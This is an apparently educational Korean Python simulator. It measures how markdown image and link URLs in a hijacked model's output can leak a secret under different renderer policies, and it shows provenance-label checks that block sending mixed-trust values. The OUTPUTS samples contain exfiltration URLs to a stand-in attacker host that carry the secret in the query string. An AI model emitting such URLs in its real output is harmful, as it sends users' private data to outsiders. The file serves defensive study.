"""70장 확장 실습: 유출 채널 차단과 출처 라벨 전파 (교육용 시뮬레이터, 네트워크 호출 없음)

1) 모델 출력(마크다운)을 '렌더링'할 때 생기는 외부 요청을 수집하고,
   렌더러 정책(없음 / 도메인 허용 목록 / 쿼리 제거 프록시)별로 비밀이 새는지 센다.
2) 값마다 출처 라벨을 달고 변환(요약·결합)을 거칠 때 라벨이 어떻게 전파되는지 보여 준다.
실제 공격 문구는 쓰지 않는다. '오염된 출력'은 이미 만들어졌다고 가정한 추상 문자열이다.
"""
import re
from dataclasses import dataclass
from urllib.parse import urlparse, parse_qs

SECRET = "SECRET-1234"   # 사용자의 비공개 데이터라고 가정
# 모델이 속아서 만든 출력이라고 가정한 세 가지 유형(도메인은 모두 예약된 예시 도메인)
OUTPUTS = {
    "정상 답변": "회의는 10시입니다. ![로고](https://cdn.example.com/logo.png)",
    "이미지 채널": f"요약입니다. ![x](https://attacker.example.net/p.png?d={SECRET})",
    "링크 채널": f"[자세히](https://attacker.example.net/r?d={SECRET})",
    "허용 도메인 악용": f"![x](https://cdn.example.com/p.png?d={SECRET})",
}
ALLOW = {"cdn.example.com"}
IMG = re.compile(r"!\[[^\]]*\]\(([^)]+)\)")
LINK = re.compile(r"(?<!!)\[[^\]]*\]\(([^)]+)\)")


def render(md, policy):
    """렌더링 시 '자동으로' 나가는 요청 목록을 돌려준다. 링크는 클릭 전까지 요청이 없다고 본다."""
    reqs = []
    for url in IMG.findall(md):
        host = urlparse(url).hostname
        if policy == "none":
            reqs.append(url)
        elif policy == "allowlist" and host in ALLOW:
            reqs.append(url)
        elif policy == "proxy_strip" and host in ALLOW:
            reqs.append(url.split("?")[0])          # 쿼리 문자열 제거 후 프록시가 대신 가져옴
    clicks = [u for u in LINK.findall(md)]           # 사용자가 누르면 나갈 수 있는 요청
    if policy != "none":
        clicks = [u for u in clicks if urlparse(u).hostname in ALLOW]
    return reqs, clicks


def leaks(urls):
    return sum(SECRET in u for u in urls)


@dataclass(frozen=True)
class V:
    value: str
    labels: frozenset


def summarize(*vals):      # 변환 결과의 라벨 = 입력 라벨의 합집합 (보수적 전파)
    return V("요약(" + ",".join(v.value[:6] for v in vals) + ")", frozenset().union(*[v.labels for v in vals]))


def may_send(v, recipient, allow):
    if any(l.startswith("untrusted") for l in v.labels):
        return False, "비신뢰 출처가 섞인 값"
    if recipient not in allow:
        return False, "허용 목록 밖 수신자"
    return True, "허용"


if __name__ == "__main__":
    print("① 렌더러 정책별 자동 요청 속 비밀 개수 (자동 / 클릭 시)")
    print(f"{'출력 유형':14s}" + "".join(f"{p:>16s}" for p in ["none", "allowlist", "proxy_strip"]))
    for name, md in OUTPUTS.items():
        row = []
        for p in ["none", "allowlist", "proxy_strip"]:
            r, c = render(md, p)
            row.append(f"{leaks(r)} / {leaks(c)}")
        print(f"{name:14s}" + "".join(f"{x:>16s}" for x in row))

    print("\n② 출처 라벨 전파")
    req = V("사용자 요청: 회의 요약을 팀에 보내 줘", frozenset({"user"}))
    mail_a = V("팀 메일 본문", frozenset({"trusted:team"}))
    mail_b = V("외부 메일 본문", frozenset({"untrusted:external"}))
    allow = {"team@example.com"}
    for title, val in [("팀 메일만 요약", summarize(req, mail_a)),
                       ("외부 메일까지 요약", summarize(req, mail_a, mail_b))]:
        ok, why = may_send(val, "team@example.com", allow)
        print(f"{title:12s} 라벨={sorted(val.labels)} → 발송 {'허용' if ok else '보류'} ({why})")
